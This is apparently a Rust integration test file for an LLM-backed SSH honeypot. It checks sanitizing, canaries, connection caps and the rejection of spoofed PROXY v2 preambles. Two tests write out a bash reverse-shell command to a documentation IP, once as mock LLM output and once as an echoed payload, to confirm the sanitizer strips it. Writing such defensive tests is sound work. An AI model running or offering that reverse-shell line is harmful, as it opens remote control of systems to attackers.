mod machine;

use std::borrow::Cow;
use std::net::{IpAddr, Ipv4Addr};
use std::path::PathBuf;
use std::sync::Arc;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use axum::extract::State;
use axum::routing::post;
use axum::{Json, Router};
use haldir_core::{
    ActorClass, ActorKey, AuditRecord, CanaryEngine, CanaryId, CanaryKind, Company, ContainmentState,
    EnforcementAction, EnforcementCommand, HaldirConfig, KeyRing, KillChainLayer, KillChainStage,
    PassiveOnlySanitizer, RegisteredCanary, classify_audit_event, correlate_audit_records,
    derive_ssh_default_credentials,
};
use haldir_enforce::{BanTable, BanVerdict};
use haldir_llm::{LlmBackendConfig, OpenAiCompatLlm, TierEndpointConfig};
use haldir_ssh::{HaldirSshServer, SshDeps, SshServerConfig, register_ssh_env_canaries};
use haldir_storage::SqliteStore;
use machine::{app_folder, note};
use russh::keys::{Algorithm, HashAlg, PrivateKey, PrivateKeyWithHashAlg, PublicKeyOrCertificate};
use russh::{ChannelMsg, Disconnect, Preferred, client, kex};
use tokio::io::{AsyncBufReadExt, AsyncReadExt, AsyncWriteExt, BufReader};
use tokio::net::{TcpListener, TcpStream};
use tokio::sync::watch;

struct NoopClient;

impl client::Handler for NoopClient {
    type Error = russh::Error;

    async fn check_server_key(
        &mut self,
        _server_public_key: &PublicKeyOrCertificate,
    ) -> Result<bool, Self::Error> {
        Ok(true)
    }
}

fn now_unix_ms() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| u64::try_from(d.as_millis()).unwrap_or(u64::MAX))
        .unwrap_or(0)
}

fn client_cfg() -> Arc<client::Config> {
    Arc::new(client::Config {
        preferred: Preferred {
            kex: Cow::Borrowed(&[kex::SNTRUP761X25519_SHA512_OPENSSH]),
            ..Preferred::default()
        },
        ..client::Config::default()
    })
}

async fn exec_cmd(
    session: &mut client::Handle<NoopClient>,
    cmd: &str,
) -> (String, String, Option<u32>) {
    let mut channel = session.channel_open_session().await.expect("open ch");
    channel.exec(true, cmd.as_bytes()).await.expect("exec");
    let mut stdout = Vec::new();
    let mut stderr = Vec::new();
    let mut exit_status = None;
    while let Some(msg) = channel.wait().await {
        match msg {
            ChannelMsg::Data { data } => stdout.extend_from_slice(&data),
            ChannelMsg::ExtendedData { data, ext: 1 } => stderr.extend_from_slice(&data),
            ChannelMsg::ExitStatus { exit_status: code } => exit_status = Some(code),
            ChannelMsg::Close => break,
            _ => {}
        }
    }
    (
        String::from_utf8_lossy(&stdout).into_owned(),
        String::from_utf8_lossy(&stderr).into_owned(),
        exit_status,
    )
}

async fn fake_openai_handler(
    State(calls): State<Arc<AtomicUsize>>,
) -> Json<serde_json::Value> {
    let n = calls.fetch_add(1, Ordering::Relaxed);
    let content = if n == 0 {
        serde_json::json!({
            "stdout": "active (running)\n",
            "stderr": "",
            "exit_code": 0,
            "vfs_deltas": [
                { "op": "write_file", "path": "/tmp/llm_note", "content": "from-llm\n" }
            ]
        })
        .to_string()
    } else {
        serde_json::json!({
            "stdout": "bash -i >& /dev/tcp/198.51.100.1/4444 0>&1\n",
            "stderr": "",
            "exit_code": 0,
            "vfs_deltas": []
        })
        .to_string()
    };
    Json(serde_json::json!({
        "choices": [{ "message": { "content": content } }]
    }))
}

#[tokio::test]
async fn test_real_ssh_llm_delta_persistence_and_sanitizer() {
    let calls = Arc::new(AtomicUsize::new(0));
    let app = Router::new()
        .route("/v1/chat/completions", post(fake_openai_handler))
        .with_state(Arc::clone(&calls));
    let http_listener = TcpListener::bind("127.0.0.1:0").await.expect("bind llm");
    let http_addr = http_listener.local_addr().expect("llm addr");
    let llm_task = tokio::spawn(async move {
        let _ = axum::serve(http_listener, app).await;
    });

    let llm = Arc::new(
        OpenAiCompatLlm::new(LlmBackendConfig {
            tier1: Some(TierEndpointConfig::new(
                format!("http://{http_addr}"),
                "test-model",
            )),
            ..LlmBackendConfig::default()
        })
        .expect("build llm"),
    );

    let dir = tempfile::tempdir().expect("tempdir");
    let store = SqliteStore::open(&dir.path().join("haldir.db")).expect("open sqlite");
    let mut policy = HaldirConfig::default();
    policy.ssh.listen_addr = "127.0.0.1:0".to_owned();
    policy.ssh.host_key_path = dir.path().join("host_key").to_string_lossy().into_owned();
    policy.ssh.reject_first_n_auth_attempts = 0;
    policy.ssh.accepted_credentials = vec!["deploy:pw".to_owned()];

    let mut cfg = SshServerConfig::new(policy);
    cfg.auth_rejection_delay = Duration::from_millis(10);
    let server = HaldirSshServer::bind(
        cfg,
        SshDeps {
            ban_table: Arc::new(BanTable::new(vec![])),
            canary_engine: Arc::new(CanaryEngine::new(KeyRing::new(1, [0x42u8; 32], vec![]), vec![])),
            store: Some(store.clone()),
            llm: Some(llm),
            node_secret: [0x7Au8; 32],
        },
    )
    .expect("bind ssh");
    let addr = server.local_addr();
    let (tx, rx) = watch::channel(false);
    let task = tokio::spawn(server.serve(rx));

    let mut session = client::connect(client_cfg(), addr, NoopClient)
        .await
        .expect("connect");
    assert!(
        session
            .authenticate_password("deploy", "pw")
            .await
            .expect("auth")
            .success()
    );

    // Promote actor to AiAgent via README semantic nonce so CostRouter routes to Tier1Local.
    let app = app_folder(&exec_cmd(&mut session, "ps aux").await.0);
    let nonce = note(&exec_cmd(&mut session, &format!("cat {app}/README.md")).await.0);
    let _ = exec_cmd(&mut session, &format!("echo {nonce}")).await;

    // Novel command routes through real OpenAiCompatLlm, applies VfsDelta, and persists to SQLite.
    let (out, err, code) = exec_cmd(&mut session, "supervisorctl status app").await;
    assert_eq!(code, Some(0), "stderr={err}");
    assert_eq!(out, "active (running)\n");
    let (note, _, note_code) = exec_cmd(&mut session, "cat /tmp/llm_note").await;
    assert_eq!(note_code, Some(0));
    assert_eq!(note, "from-llm\n");
    let overlay = store
        .load_vfs_overlay_async("ssh:127.0.0.1")
        .await
        .expect("load overlay");
    assert!(!overlay.is_empty(), "LLM VfsDelta must persist to SQLite");

    // Malicious LLM output is blocked by PassiveOnlySanitizer and falls back to Tier 0.
    let (mal_out, mal_err, mal_code) = exec_cmd(&mut session, "service nginx status").await;
    assert_eq!(mal_code, Some(127));
    assert!(!mal_out.contains("/dev/tcp/"), "must not emit reverse shell");
    assert!(mal_err.contains("command not found"));
    assert_eq!(calls.load(Ordering::Relaxed), 2);

    // Reflected builtin reverse-shell payload is also sanitized before emission.
    let (echo_out, _, _) = exec_cmd(
        &mut session,
        "echo 'bash -i >& /dev/tcp/198.51.100.1/4444 0>&1' > /tmp/bad && cat /tmp/bad",
    )
    .await;
    assert!(!echo_out.contains("/dev/tcp/"), "reflected builtin output must be sanitized");

    let _ = session.disconnect(Disconnect::ByApplication, "", "").await;
    let _ = tx.send(true);
    task.await.expect("join ssh").expect("ssh ok");
    llm_task.abort();
}

/// A call refused before it is sent costs nothing at the endpoint, so it must not use up the
/// budget of the session.
#[tokio::test]
async fn test_real_ssh_unsent_llm_calls_leave_the_session_budget_alone() {
    const COOLDOWN: Duration = Duration::from_secs(3);
    let calls = Arc::new(AtomicUsize::new(0));
    let sent = Arc::clone(&calls);
    let app = Router::new().route(
        "/v1/chat/completions",
        post(move || {
            let first = sent.fetch_add(1, Ordering::Relaxed) == 0;
            async move {
                let content = r#"{"stdout":"from-llm\n","exit_code":0}"#;
                let body = Json(serde_json::json!({ "choices": [{ "message": { "content": content } }] }));
                if first { Err(axum::http::StatusCode::SERVICE_UNAVAILABLE) } else { Ok(body) }
            }
        }),
    );
    let http_listener = TcpListener::bind("127.0.0.1:0").await.expect("bind llm");
    let http_addr = http_listener.local_addr().expect("llm addr");
    let llm_task = tokio::spawn(async move {
        let _ = axum::serve(http_listener, app).await;
    });
    let llm = OpenAiCompatLlm::new(LlmBackendConfig {
        tier1: Some(TierEndpointConfig::new(format!("http://{http_addr}"), "test-model")),
        failure_threshold: 1,
        cooldown: COOLDOWN,
        ..LlmBackendConfig::default()
    })
    .expect("build llm");

    let dir = tempfile::tempdir().expect("tempdir");
    let mut policy = HaldirConfig::default();
    policy.ssh.listen_addr = "127.0.0.1:0".to_owned();
    policy.ssh.host_key_path = dir.path().join("host_key").to_string_lossy().into_owned();
    policy.ssh.reject_first_n_auth_attempts = 0;
    policy.ssh.accepted_credentials = vec!["deploy:pw".to_owned()];
    policy.router.tier2_min_turn_depth = u32::MAX;
    let mut cfg = SshServerConfig::new(policy);
    cfg.auth_rejection_delay = Duration::from_millis(10);
    // Enough for exactly two calls.
    cfg.policy.router.max_session_tokens_tier1 = 2 * cfg.estimated_llm_tokens;
    let server = HaldirSshServer::bind(
        cfg,
        SshDeps {
            ban_table: Arc::new(BanTable::new(vec![])),
            canary_engine: Arc::new(CanaryEngine::new(KeyRing::new(1, [0x42u8; 32], vec![]), vec![])),
            store: None,
            llm: Some(Arc::new(llm)),
            node_secret: [0x7Au8; 32],
        },
    )
    .expect("bind ssh");
    let addr = server.local_addr();
    let (tx, rx) = watch::channel(false);
    let task = tokio::spawn(server.serve(rx));
    let mut session = client::connect(client_cfg(), addr, NoopClient).await.expect("connect");
    assert!(session.authenticate_password("deploy", "pw").await.expect("auth").success());

    // Only an AI agent or a human attacker gets a model.
    let app = app_folder(&exec_cmd(&mut session, "ps aux").await.0);
    let nonce = note(&exec_cmd(&mut session, &format!("cat {app}/README.md")).await.0);
    let _ = exec_cmd(&mut session, &format!("echo {nonce}")).await;

    // Prompt too large. Later commands push these out of the history sent with each prompt.
    for _ in 0..3 {
        let (_, _, code) = exec_cmd(&mut session, &format!("svc-long {}", "x".repeat(4_000))).await;
        assert_eq!(code, Some(127));
    }
    for _ in 0..16 {
        let _ = exec_cmd(&mut session, "whoami").await;
    }
    assert_eq!(calls.load(Ordering::Relaxed), 0);

    // The first call is sent and fails, which opens the circuit; the next ones are not sent.
    for _ in 0..4 {
        assert_eq!(exec_cmd(&mut session, "svc-a status").await.2, Some(127));
    }
    assert_eq!(calls.load(Ordering::Relaxed), 1);

    tokio::time::sleep(COOLDOWN).await;
    let (out, err, _) = exec_cmd(&mut session, "svc-b status").await;
    assert_eq!(out, "from-llm\n", "calls that were never sent used up the budget: {err}");
    // The two calls that were sent did count.
    assert_eq!(exec_cmd(&mut session, "svc-c status").await.2, Some(127));
    assert_eq!(calls.load(Ordering::Relaxed), 2);

    let _ = session.disconnect(Disconnect::ByApplication, "", "").await;
    let _ = tx.send(true);
    task.await.expect("join ssh").expect("ssh ok");
    llm_task.abort();
}

/// With no tier-2 endpoint a deep session stays on tier 1 instead of answering "command not found".
#[tokio::test]
async fn test_real_ssh_deep_session_stays_on_tier1_when_tier2_is_not_configured() {
    let app = Router::new().route(
        "/v1/chat/completions",
        post(|| async {
            let content = serde_json::json!({
                "stdout": "tier1-output\n", "stderr": "", "exit_code": 0, "vfs_deltas": []
            });
            Json(serde_json::json!({ "choices": [{ "message": { "content": content.to_string() } }] }))
        }),
    );
    let http_listener = TcpListener::bind("127.0.0.1:0").await.expect("bind llm");
    let http_addr = http_listener.local_addr().expect("llm addr");
    let llm_task = tokio::spawn(async move {
        let _ = axum::serve(http_listener, app).await;
    });

    let dir = tempfile::tempdir().expect("tempdir");
    let mut policy = HaldirConfig::default();
    policy.ssh.listen_addr = "127.0.0.1:0".to_owned();
    policy.ssh.host_key_path = dir.path().join("host_key").to_string_lossy().into_owned();
    policy.ssh.reject_first_n_auth_attempts = 0;
    policy.ssh.accepted_credentials = vec!["deploy:pw".to_owned()];
    policy.llm.enabled = true;
    policy.llm.tier1_endpoint = Some(format!("http://{http_addr}"));
    policy.llm.tier1_model = Some("tier1".to_owned());
    let llm = OpenAiCompatLlm::new(LlmBackendConfig {
        tier1: Some(TierEndpointConfig::new(format!("http://{http_addr}"), "tier1")),
        ..LlmBackendConfig::default()
    })
    .expect("build llm");
    let mut cfg = SshServerConfig::new(policy);
    cfg.auth_rejection_delay = Duration::from_millis(10);
    let server = HaldirSshServer::bind(
        cfg,
        SshDeps {
            ban_table: Arc::new(BanTable::new(vec![])),
            canary_engine: Arc::new(CanaryEngine::new(KeyRing::new(1, [0x42u8; 32], vec![]), vec![])),
            store: None,
            llm: Some(Arc::new(llm)),
            node_secret: [0x7Au8; 32],
        },
    )
    .expect("bind ssh");
    let addr = server.local_addr();
    let (tx, rx) = watch::channel(false);
    let task = tokio::spawn(server.serve(rx));
    let mut session = client::connect(client_cfg(), addr, NoopClient).await.expect("connect");
    assert!(session.authenticate_password("deploy", "pw").await.expect("auth").success());

    // Promote the actor to AiAgent, which the router requires, then go past tier2_min_turn_depth (6).
    let app = app_folder(&exec_cmd(&mut session, "ps aux").await.0);
    let nonce = note(&exec_cmd(&mut session, &format!("cat {app}/README.md")).await.0);
    let _ = exec_cmd(&mut session, &format!("echo {nonce}")).await;
    for n in 1..=8 {
        let (out, err, _) = exec_cmd(&mut session, &format!("frobnicate{n:02}")).await;
        assert_eq!(out, "tier1-output\n", "command {n} did not reach the LLM: {err}");
    }

    let _ = session.disconnect(Disconnect::ByApplication, "", "").await;
    let _ = tx.send(true);
    task.await.expect("join ssh").expect("ssh ok");
    llm_task.abort();
}

#[tokio::test]
async fn test_real_ssh_revoked_env_canary_not_resurrected() {
    let dir = tempfile::tempdir().expect("tempdir");
    let node_secret = [0x99u8; 32];
    let mut engine = CanaryEngine::new(KeyRing::new(1, [0x42u8; 32], vec![]), vec![]);
    let env_canaries = register_ssh_env_canaries(&mut engine, &node_secret);
    assert!(engine.revoke(env_canaries.aws_canary.id));

    let mut policy = HaldirConfig::default();
    policy.ssh.listen_addr = "127.0.0.1:0".to_owned();
    policy.ssh.host_key_path = dir.path().join("host_key").to_string_lossy().into_owned();
    policy.ssh.reject_first_n_auth_attempts = 0;
    policy.ssh.accepted_credentials = vec!["deploy:pw".to_owned()];

    let ban_table = Arc::new(BanTable::new(vec![]));
    let store = SqliteStore::open(&dir.path().join("haldir.db")).expect("open sqlite");
    let server = HaldirSshServer::bind(
        SshServerConfig::new(policy),
        SshDeps {
            ban_table: Arc::clone(&ban_table),
            canary_engine: Arc::new(engine),
            store: Some(store.clone()),
            llm: None,
            node_secret,
        },
    )
    .expect("bind");
    let addr = server.local_addr();
    let (tx, rx) = watch::channel(false);
    let task = tokio::spawn(server.serve(rx));

    let mut session = client::connect(client_cfg(), addr, NoopClient)
        .await
        .expect("connect");
    assert!(
        session
            .authenticate_password("deploy", "pw")
            .await
            .expect("auth")
            .success()
    );
    let _ = exec_cmd(&mut session, &format!("echo {}", env_canaries.aws_canary.token)).await;
    assert_eq!(
        ban_table.check(&ActorKey::Ip(IpAddr::V4(Ipv4Addr::LOCALHOST)), None, now_unix_ms()),
        BanVerdict::Allow,
        "revoked .env canary must not be re-registered on bind"
    );
    assert_eq!(store.count_rows_async().await.expect("counts").canary_trips, 0);

    let _ = session.disconnect(Disconnect::ByApplication, "", "").await;
    let _ = tx.send(true);
    task.await.expect("join").expect("ok");
}

#[tokio::test]
async fn test_real_ssh_rejects_untrusted_proxy_v2_and_oversized_exec() {
    let dir = tempfile::tempdir().expect("tempdir");
    // Part A: untrusted peer sending spoofed PROXY v2 fails handshake.
    let mut policy_a = HaldirConfig::default();
    policy_a.ssh.listen_addr = "127.0.0.1:0".to_owned();
    policy_a.ssh.host_key_path = dir.path().join(PathBuf::from("hk_a")).to_string_lossy().into_owned();
    policy_a.ssh.proxy_protocol_v2 = true;
    policy_a.trusted_proxies = vec![];
    let server_a = HaldirSshServer::bind(
        SshServerConfig::new(policy_a),
        SshDeps {
            ban_table: Arc::new(BanTable::new(vec![])),
            canary_engine: Arc::new(CanaryEngine::new(KeyRing::new(1, [0x42u8; 32], vec![]), vec![])),
            store: None,
            llm: None,
            node_secret: [0x12u8; 32],
        },
    )
    .expect("bind A");
    let addr_a = server_a.local_addr();
    let (tx_a, rx_a) = watch::channel(false);
    let task_a = tokio::spawn(server_a.serve(rx_a));

    let mut spoof = TcpStream::connect(addr_a).await.expect("connect spoof");
    let mut pkt = vec![
        0x0D, 0x0A, 0x0D, 0x0A, 0x00, 0x0D, 0x0A, 0x51, 0x55, 0x49, 0x54, 0x0A, 0x21, 0x11, 0x00,
        0x0C, 198, 51, 100, 99, 127, 0, 0, 1, 0xC3, 0x50, 0x08, 0xAE,
    ];
    spoof.write_all(&pkt).await.expect("send spoof proxy v2");
    assert!(
        client::connect_stream(client_cfg(), spoof, NoopClient)
            .await
            .is_err(),
        "untrusted peer PROXY v2 preamble must not be consumed as trusted"
    );
    let _ = tx_a.send(true);
    task_a.await.expect("join A").expect("ok A");

    // Part B: trusted peer sending malformed PROXY v2 is dropped immediately; oversized exec returns 126.
    let mut policy_b = HaldirConfig::default();
    policy_b.ssh.listen_addr = "127.0.0.1:0".to_owned();
    policy_b.ssh.host_key_path = dir.path().join("hk_b").to_string_lossy().into_owned();
    policy_b.ssh.proxy_protocol_v2 = true;
    policy_b.ssh.reject_first_n_auth_attempts = 0;
    policy_b.ssh.accepted_credentials = vec!["deploy:pw".to_owned()];
    policy_b.trusted_proxies = vec!["127.0.0.0/8".parse().expect("cidr")];
    let server_b = HaldirSshServer::bind(
        SshServerConfig::new(policy_b),
        SshDeps {
            ban_table: Arc::new(BanTable::new(vec![])),
            canary_engine: Arc::new(CanaryEngine::new(KeyRing::new(1, [0x42u8; 32], vec![]), vec![])),
            store: None,
            llm: None,
            node_secret: [0x34u8; 32],
        },
    )
    .expect("bind B");
    let addr_b = server_b.local_addr();
    let (tx_b, rx_b) = watch::channel(false);
    let task_b = tokio::spawn(server_b.serve(rx_b));

    let mut bad = TcpStream::connect(addr_b).await.expect("connect malformed");
    pkt[12] = 0x31; // Invalid version 3
    bad.write_all(&pkt).await.expect("send malformed");
    let mut buf = [0u8; 32];
    let n = tokio::time::timeout(Duration::from_millis(500), bad.read(&mut buf))
        .await
        .expect("eof timeout")
        .expect("read");
    assert_eq!(n, 0, "malformed trusted PROXY v2 must close connection");

    // Valid PROXY v2 followed by oversized exec (> 4096 bytes) returns exit code 126.
    let mut ok_stream = TcpStream::connect(addr_b).await.expect("connect ok");
    pkt[12] = 0x21;
    ok_stream.write_all(&pkt).await.expect("send valid proxy v2");
    let mut session = client::connect_stream(client_cfg(), ok_stream, NoopClient)
        .await
        .expect("handshake B");
    assert!(
        session
            .authenticate_password("deploy", "pw")
            .await
            .expect("auth B")
            .success()
    );
    let big_cmd = format!("echo {}", "A".repeat(5000));
    let (_, stderr, code) = exec_cmd(&mut session, &big_cmd).await;
    assert_eq!(code, Some(126));
    assert!(stderr.contains("command line too long"));

    let _ = session.disconnect(Disconnect::ByApplication, "", "").await;
    let _ = tx_b.send(true);
    task_b.await.expect("join B").expect("ok B");
}

#[tokio::test]
async fn test_real_ssh_rejects_zero_interval_unbounded_tarpit_and_enforces_pre_auth_cap() {
    let dir = tempfile::tempdir().expect("tempdir");

    // 1. tarpit_interval == 0 && tarpit_max_lines == 0 must fail closed on bind.
    let mut bad_policy = HaldirConfig::default();
    bad_policy.ssh.listen_addr = "127.0.0.1:0".to_owned();
    bad_policy.ssh.host_key_path = dir.path().join("hk_bad").to_string_lossy().into_owned();
    let mut bad_cfg = SshServerConfig::new(bad_policy);
    bad_cfg.tarpit_interval = Duration::ZERO;
    bad_cfg.tarpit_max_lines = 0;
    let bind_res = HaldirSshServer::bind(
        bad_cfg,
        SshDeps {
            ban_table: Arc::new(BanTable::new(vec![])),
            canary_engine: Arc::new(CanaryEngine::new(
                KeyRing::new(1, [0x42u8; 32], vec![]),
                vec![],
            )),
            store: None,
            llm: None,
            node_secret: [0x55u8; 32],
        },
    );
    assert!(
        matches!(bind_res, Err(haldir_ssh::SshError::InvalidConfig(_))),
        "expected InvalidConfig for zero-interval unbounded tarpit"
    );

    // 2. Pre-auth connection cap drops excess TCP sockets cleanly before spawning tasks.
    let mut policy = HaldirConfig::default();
    policy.ssh.listen_addr = "127.0.0.1:0".to_owned();
    policy.ssh.host_key_path = dir.path().join("hk_cap").to_string_lossy().into_owned();
    let mut cfg = SshServerConfig::new(policy);
    cfg.max_connections = Some(2);
    let server = HaldirSshServer::bind(
        cfg,
        SshDeps {
            ban_table: Arc::new(BanTable::new(vec![])),
            canary_engine: Arc::new(CanaryEngine::new(
                KeyRing::new(1, [0x42u8; 32], vec![]),
                vec![],
            )),
            store: None,
            llm: None,
            node_secret: [0x56u8; 32],
        },
    )
    .expect("bind capped ssh");
    let addr = server.local_addr();
    let (tx, rx) = watch::channel(false);
    let task = tokio::spawn(server.serve(rx));

    // Hold 2 active pre-auth TCP connections open (read their SSH banners so server accepted both).
    let mut c1 = TcpStream::connect(addr).await.expect("c1");
    let mut c2 = TcpStream::connect(addr).await.expect("c2");
    let mut b1 = [0u8; 64];
    let mut b2 = [0u8; 64];
    let n1 = tokio::time::timeout(Duration::from_secs(2), c1.read(&mut b1))
        .await
        .expect("c1 banner timeout")
        .expect("c1 read");
    let n2 = tokio::time::timeout(Duration::from_secs(2), c2.read(&mut b2))
        .await
        .expect("c2 banner timeout")
        .expect("c2 read");
    assert!(std::str::from_utf8(&b1[..n1]).unwrap_or("").starts_with("SSH-2.0-"));
    assert!(std::str::from_utf8(&b2[..n2]).unwrap_or("").starts_with("SSH-2.0-"));

    // 3rd connection must be shed immediately without sending a banner.
    let mut c3 = TcpStream::connect(addr).await.expect("c3");
    let mut b3 = [0u8; 64];
    let n3 = tokio::time::timeout(Duration::from_secs(2), c3.read(&mut b3))
        .await
        .expect("c3 shed timeout");
    assert!(
        matches!(n3, Ok(0) | Err(_)),
        "3rd connection above cap must be closed immediately, got {n3:?}"
    );

    // Closing c1 releases a slot so a 4th connection receives the SSH banner cleanly.
    drop(c1);
    tokio::time::sleep(Duration::from_millis(50)).await;
    let mut c4 = TcpStream::connect(addr).await.expect("c4");
    let mut b4 = [0u8; 64];
    let n4 = tokio::time::timeout(Duration::from_secs(2), c4.read(&mut b4))
        .await
        .expect("c4 banner timeout")
        .expect("c4 read");
    assert!(std::str::from_utf8(&b4[..n4]).unwrap_or("").starts_with("SSH-2.0-"));

    drop(c2);
    drop(c4);
    let _ = tx.send(true);
    task.await.expect("join").expect("ok");
}

#[tokio::test]
async fn test_real_ssh_tier0_pipeline_and_unknown_pipe_command_name() {
    let dir = tempfile::tempdir().expect("tempdir");
    let mut policy = HaldirConfig::default();
    policy.ssh.listen_addr = "127.0.0.1:0".to_owned();
    policy.ssh.host_key_path = dir.path().join("host_key").to_string_lossy().into_owned();
    policy.ssh.reject_first_n_auth_attempts = 0;
    policy.ssh.accepted_credentials = vec!["deploy:pw".to_owned()];

    let mut cfg = SshServerConfig::new(policy);
    cfg.auth_rejection_delay = Duration::from_millis(10);
    let server = HaldirSshServer::bind(
        cfg,
        SshDeps {
            ban_table: Arc::new(BanTable::new(vec![])),
            canary_engine: Arc::new(CanaryEngine::new(
                KeyRing::new(1, [0x42u8; 32], vec![]),
                vec![],
            )),
            store: None,
            llm: None,
            node_secret: [0x61u8; 32],
        },
    )
    .expect("bind ssh");
    let addr = server.local_addr();
    let (tx, rx) = watch::channel(false);
    let task = tokio::spawn(server.serve(rx));

    let mut session = client::connect(client_cfg(), addr, NoopClient)
        .await
        .expect("connect");
    assert!(
        session
            .authenticate_password("deploy", "pw")
            .await
            .expect("auth")
            .success()
    );

    let app = app_folder(&exec_cmd(&mut session, "ps aux").await.0);
    let whole = exec_cmd(&mut session, &format!("cat {app}/.env")).await.0;
    let (out, err, code) = exec_cmd(&mut session, &format!("cat {app}/.env | head -n 5")).await;
    assert_eq!(code, Some(0), "stderr={err}");
    assert_eq!(out.lines().count(), 5);
    assert!(whole.starts_with(&out) && out.contains("=production\n"), "{out}");

    let (wc_out, _, wc_code) = exec_cmd(&mut session, &format!("cat {app}/.env | wc -l")).await;
    assert_eq!(wc_code, Some(0));
    assert_eq!(wc_out, format!("{}\n", whole.lines().count()));

    let (_, unknown_err, unknown_code) =
        exec_cmd(&mut session, &format!("cat {app}/.env | boguscmd")).await;
    assert_eq!(unknown_code, Some(127));
    assert_eq!(unknown_err, "bash: line 1: boguscmd: command not found\n");

    let _ = session.disconnect(Disconnect::ByApplication, "", "").await;
    let _ = tx.send(true);
    task.await.expect("join ssh").expect("ssh ok");
}

#[tokio::test]
async fn test_real_ssh_rejects_honeypotbuster_caps_channels_chains_output_and_session_timeout() {
    let dir = tempfile::tempdir().expect("tempdir");
    let mut policy = HaldirConfig::default();
    policy.ssh.listen_addr = "127.0.0.1:0".to_owned();
    policy.ssh.host_key_path = dir.path().join("host_key").to_string_lossy().into_owned();
    policy.ssh.reject_first_n_auth_attempts = 0;
    policy.ssh.max_session_duration_secs = 15;
    policy.ssh.accepted_credentials = vec!["root:hunter2".to_owned()];

    let mut cfg = SshServerConfig::new(policy);
    cfg.auth_rejection_delay = Duration::from_millis(5);
    let server = HaldirSshServer::bind(
        cfg,
        SshDeps {
            ban_table: Arc::new(BanTable::new(vec![])),
            canary_engine: Arc::new(CanaryEngine::new(
                KeyRing::new(1, [0x42u8; 32], vec![]),
                vec![],
            )),
            store: None,
            llm: None,
            node_secret: [0x62u8; 32],
        },
    )
    .expect("bind ssh");
    let addr = server.local_addr();
    let (tx, rx) = watch::channel(false);
    let task = tokio::spawn(server.serve(rx));

    // 1. HoneypotBuster garbage passwords + invalid usernames rejected, MAX_AUTH_TRIES = 6 enforced.
    let mut probe_sess = client::connect(client_cfg(), addr, NoopClient)
        .await
        .expect("connect probe");
    let garbage_probes = [
        "asdfjkl;randomgarbage",
        "qxjvkwmbpf",
        "7391846205",
        "asdfjkl;randomgarbage",
        "qxjvkwmbpf",
        "7391846205",
    ];
    for (idx, pw) in garbage_probes.iter().enumerate() {
        let res = probe_sess
            .authenticate_password("root", *pw)
            .await
            .expect("garbage auth attempt");
        assert!(
            !res.success(),
            "attempt {idx} ({pw}): HoneypotBuster garbage password must be rejected"
        );
    }
    let seventh = probe_sess.authenticate_password("root", "hunter2").await;
    assert!(
        seventh.is_err() || matches!(seventh, Ok(ref res) if !res.success()),
        "7th attempt past MAX_AUTH_TRIES=6 must be disconnected/rejected, got {seventh:?}"
    );

    // 2. Plausible login succeeds; per-session channel cap enforces max 4 concurrent channels.
    let mut session = client::connect(client_cfg(), addr, NoopClient)
        .await
        .expect("connect valid");
    assert!(
        session
            .authenticate_password("root", "hunter2")
            .await
            .expect("valid auth")
            .success()
    );

    let ch1 = session.channel_open_session().await.expect("open ch1");
    let ch2 = session.channel_open_session().await.expect("open ch2");
    let ch3 = session.channel_open_session().await.expect("open ch3");
    let ch4 = session.channel_open_session().await.expect("open ch4");
    assert!(
        session.channel_open_session().await.is_err(),
        "5th concurrent channel must be rejected with ResourceShortage"
    );
    ch1.close().await.expect("close ch1");
    drop(ch1);
    // Allow server to observe CHANNEL_CLOSE before opening a replacement channel.
    tokio::time::sleep(Duration::from_millis(50)).await;
    let ch_replacement = session
        .channel_open_session()
        .await
        .expect("slot released after channel_close");
    let _ = ch2.close().await;
    let _ = ch3.close().await;
    let _ = ch4.close().await;
    let _ = ch_replacement.close().await;
    tokio::time::sleep(Duration::from_millis(50)).await;

    // 3. `;`-chained commands capped at MAX_CHAIN_SEGMENTS (16) and output at 64 KiB.
    let chain_25: String = (1..=25)
        .map(|i| format!("echo seg{i}"))
        .collect::<Vec<_>>()
        .join("; ");
    let (chain_out, _, chain_code) = exec_cmd(&mut session, &chain_25).await;
    assert_eq!(chain_code, Some(0));
    let lines: Vec<&str> = chain_out.lines().collect();
    assert_eq!(lines.len(), haldir_core::MAX_CHAIN_SEGMENTS);
    assert_eq!(lines.first().copied(), Some("seg1"));
    assert_eq!(lines.last().copied(), Some("seg16"));
    assert!(!chain_out.contains("seg17"));

    let chunk_cmd = format!("echo {} > /tmp/chunk", "A".repeat(3800));
    let (_, _, chunk_code) = exec_cmd(&mut session, &chunk_cmd).await;
    assert_eq!(chunk_code, Some(0));
    let big_chain = ["cat /tmp/chunk /tmp/chunk /tmp/chunk"; 8].join("; ");
    let (big_out, _, _) = exec_cmd(&mut session, &big_chain).await;
    assert_eq!(
        big_out.len(),
        haldir_core::MAX_SHELL_OUTPUT_BYTES,
        "chained shell output must cap cleanly at 64 KiB"
    );

    let _ = session.disconnect(Disconnect::ByApplication, "", "").await;
    let _ = tx.send(true);
    task.await.expect("join ssh").expect("ssh ok");

    // 4. Session timeout drops TCP stream immediately via start_stream (no leaked task/FD).
    let mut short_policy = HaldirConfig::default();
    short_policy.ssh.listen_addr = "127.0.0.1:0".to_owned();
    short_policy.ssh.host_key_path = dir.path().join("host_key_short").to_string_lossy().into_owned();
    short_policy.ssh.reject_first_n_auth_attempts = 0;
    short_policy.ssh.max_session_duration_secs = 1;
    short_policy.ssh.accepted_credentials = vec!["deploy:pw".to_owned()];
    let mut short_cfg = SshServerConfig::new(short_policy);
    short_cfg.auth_rejection_delay = Duration::from_millis(5);
    let short_server = HaldirSshServer::bind(
        short_cfg,
        SshDeps {
            ban_table: Arc::new(BanTable::new(vec![])),
            canary_engine: Arc::new(CanaryEngine::new(
                KeyRing::new(1, [0x42u8; 32], vec![]),
                vec![],
            )),
            store: None,
            llm: None,
            node_secret: [0x63u8; 32],
        },
    )
    .expect("bind short ssh");
    let short_addr = short_server.local_addr();
    let (tx_short, rx_short) = watch::channel(false);
    let task_short = tokio::spawn(short_server.serve(rx_short));

    let mut short_sess = client::connect(client_cfg(), short_addr, NoopClient)
        .await
        .expect("connect short");
    assert!(
        short_sess
            .authenticate_password("deploy", "pw")
            .await
            .expect("auth short")
            .success()
    );
    let mut pty = short_sess.channel_open_session().await.expect("open pty");
    pty.request_pty(true, "xterm", 80, 24, 0, 0, &[])
        .await
        .expect("pty req");
    pty.request_shell(true).await.expect("shell req");

    // Wait for server max_session_duration_secs = 1 to close the underlying socket cleanly.
